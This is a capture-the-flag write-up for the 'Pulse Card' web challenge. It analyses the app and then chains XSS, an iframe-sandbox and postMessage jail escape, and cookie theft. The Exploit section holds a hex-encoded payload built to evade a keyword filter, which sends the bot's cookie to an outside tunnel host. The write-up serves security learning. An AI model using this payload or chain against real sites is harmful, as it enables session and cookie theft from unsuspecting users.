# Pulse Card

Category: Web exploit

Difficulty: Gold-III

Exploit chain: XSS + Jail Escape + Cookie Theft

------
## Analysis
### app.py
`TOKENS`: a global variable, a dict storing key–value pairs
`current_sid`:
  + Gets the `sid` value from the cookie
  + If there isn't one, returns a random `sid` value
`attach_sid`:
  + Returns a `Set-Cookie` header with the `sid` value in the response
`widget_for_sid`:
  + Checks whether the given filename/sid pair is actually a property of `WIDGETS`
`/export`:
  + Calls `current_sid` and assigns the result to `sid`
  + Takes the value of the `X-Card-Token` header and stores it in `token`
  + Looks up the value for key `token` in `TOKENS` and compares it to `sid`; if they differ, returns "bad token"
  + Checks whether the request's `Content-Type` header is `application/javascript`
  + Reads the entire raw request body and saves it to a randomly named `.js` file
  + Stores it in `WIDGETS` (key–value) with the key being the js filename and the value being `sid`
  + Responds with the js filename and also calls `attach_sid`
`/preview`:
  + Calls `current_sid` and assigns the result to `sid`
  + Generates a random token
  + Stores key = token, value = sid in `TOKENS`
  + Responds by rendering `preview.html`, which returns the token string (inside `preview.html` there's a `<script>` tag that creates a `CARD_TOKEN` property on the `window` object, set to the token value)
  + Also sets a [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy) header
  + From `/preview`, XMLHttpRequest (AJAX), WebSocket, `fetch()`, `<a ping>`, and EventSource are allowed to reach only the same origin
`/review`:
  + Calls `current_sid` and assigns the result to `sid`
  + Takes the value of the `widget` parameter and assigns it to `widget_name`
  + Checks whether the filename is valid
  + Uses `widget_for_sid` to check whether the file the user submitted actually belongs to them
  + Builds the response by rendering `review.html` (inside `review.html`, a `<script>` tag with a `src` attribute opens the js file)
  + Also sets a [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy) header
  + From `/review`, XMLHttpRequest, WebSocket, `fetch()`, and `<a ping>` can send requests to any URL except the `data:`, `blob:`, and `filesystem:` schemes
`/report`:
  + Takes an input value and checks whether it starts with `http://` or `https://`
  + Passes it to the bot (`bot.py`) as the URL value
### bot.py
  + Stores the flag value in `FLAG`
  + Initializes a `webdriver.Chrome` bot
  + Has the bot navigate to `http://localhost:5000/review` → loads origin `http://localhost:5000`
  + Adds a cookie to the bot, setting the `FLAG` value as the cookie value; the cookie's path is restricted to `/review`, meaning it is only sent when the bot visits `http://localhost:5000/review`
  + The bot then visits the URL supplied by the user via `/report` in `app.py`
### preview.html
  + Creates a `CARD_TOKEN` property on the `window` object, set to the token value
  + Listens for [postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) from pages whose origin is `null`
  + Passes the received data into a `run()` function, which checks it against a blacklist of words; if none are found, it executes the code using `Function` + `with(jail)`
## Vulnerability hunting
  + It's fairly obvious: to get the flag → read the bot's cookie → the bot visits `/review`. But to read the cookie when the bot visits `/review`, we need to execute JS and send it out to an attacker-controlled server
  + So we need to find a place in the app where JS can run → `/review` (since a `<script>` tag with a `src` attribute pointing to a js file will execute the JS inside it) → which requires uploading a js file via `/export` → but to upload a js file, you must own a property in `TOKENS`
  + To get a property in `TOKENS`, you need to hit `/preview`, since it returns the token in its response, and `sid` will be set via the `Set-Cookie` header (the browser remembers the cookie and automatically attaches it on subsequent requests)
  + A couple of notes:
    + If you simply visit `/preview` to grab the token from the response and then upload a js file, even if that succeeds, the bot still can't reach it through `/review` and execute the js file, because it doesn't have your `sid`
    + If you visit `/preview` to grab the token and then set up an html page on your own server to trick the bot into uploading with that token, that also won't work, because in modern browsers cookies are one of the [forbidden request headers that can't be modified during a request](https://developer.mozilla.org/en-US/docs/Glossary/Forbidden_request_header)
  + So after visiting `/preview`, how do we execute code and access things? Looking back at `preview.html`, we see that `/preview` listens for [window.postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) and executes the received data
  + To send a postMessage, we need `window.open()` to load a new page → which requires us to already be able to execute JS
  + To kick off the attack, we need a starting point capable of running JS → so we host our own html file with `Content-Type: text/html`, so that when the driver does `driver.get(url)`, it loads and executes our JS
  + Next, to work around the restrictions in `/preview.html`, we need to study the [sandbox attribute values of `<iframe>`](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
  + We need to use three sandbox attributes: `allow-scripts` (lets the page run scripts), `allow-popups` (lets it open new windows), `allow-popups-to-escape-sandbox` (lets the new browsing context open without inheriting the sandbox's security restrictions) — and we must NOT use `allow-same-origin`, because that would make the origin no longer `null`
  + However, the data sent to `/preview.html` is filtered for sensitive words like `script`, `window`, `onload`, etc. We can get around this using the [`unescape`](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/unescape) function (note: this function only exists in browsers, not in standard JS engines)
  + After that, it just takes a bit of JS knowledge to write a script that: from `/preview` → grabs the token from `CARD_TOKEN` on the loaded page → uploads a file via `/export` → visits `/review` so the cookie is attached and the uploaded js file runs → reads the cookie and sends it back to our server
## Exploit
  + Here's the server setup I used as reference:
```
import flask
app = flask.Flask(__name__)
@app.route('/test.html')
def index():
    header = {'Content-Type': 'text/html'}
    payload = (
       '<!DOCTYPE html>'
        '<html>'
        '<body>'
        '<iframe sandbox="allow-scripts allow-popups allow-popups-to-escape-sandbox" srcdoc="<!DOCTYPE html><html><body><script>var w = window.open(&quot;http://localhost:5000/preview&quot;);setTimeout(function(){w.postMessage(&quot;[][&apos;con&apos;+&apos;structor&apos;][&apos;con&apos;+&apos;structor&apos;](unescape(&apos;%66%65%74%63%68%28%27%68%74%74%70%3a%2f%2f%6c%6f%63%61%6c%68%6f%73%74%3a%35%30%30%30%2f%65%78%70%6f%72%74%27%2c%20%7b%6d%65%74%68%6f%64%3a%20%27%50%4f%53%54%27%2c%20%68%65%61%64%65%72%73%3a%20%7b%27%43%6f%6e%74%65%6e%74%2d%54%79%70%65%27%3a%20%27%61%70%70%6c%69%63%61%74%69%6f%6e%2f%6a%61%76%61%73%63%72%69%70%74%27%2c%20%27%58%2d%43%61%72%64%2d%54%6f%6b%65%6e%27%3a%20%43%41%52%44%5f%54%4f%4b%45%4e%7d%2c%20%62%6f%64%79%3a%20%27%66%65%74%63%68%28%5c%22%68%74%74%70%73%3a%2f%2f%72%61%6e%67%65%2d%66%6c%79%69%6e%67%2d%70%6f%6c%69%73%68%65%64%2d%63%68%61%69%6e%2e%74%72%79%63%6c%6f%75%64%66%6c%61%72%65%2e%63%6f%6d%2f%3f%66%6c%61%67%3d%5c%22%2b%64%6f%63%75%6d%65%6e%74%2e%63%6f%6f%6b%69%65%29%27%7d%29%2e%74%68%65%6e%28%72%20%3d%3e%20%72%2e%74%65%78%74%28%29%29%2e%74%68%65%6e%28%6e%61%6d%65%20%3d%3e%20%7b%77%69%6e%64%6f%77%2e%6c%6f%63%61%74%69%6f%6e%3d%27%68%74%74%70%3a%2f%2f%6c%6f%63%61%6c%68%6f%73%74%3a%35%30%30%30%2f%72%65%76%69%65%77%3f%77%69%64%67%65%74%3d%27%2b%6e%61%6d%65%7d%29%3b&apos;))()&quot;,&quot;*&quot;)},1000)</script></body></html>">'
        '</iframe>'
        '</body>'
        '</html>'	
    )
    return flask.Response(payload, headers=header)
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=4444)
```
  + Run the Python script, use Cloudflare Tunnel / ngrok to expose a public URL
  + Submit it to `/report` with the malicious URL
  + Grab the flag

    <img width="1919" height="790" alt="screenshot_blurred" src="https://github.com/user-attachments/assets/14791115-6dbf-4b62-a1ca-b4399a0dd799" />
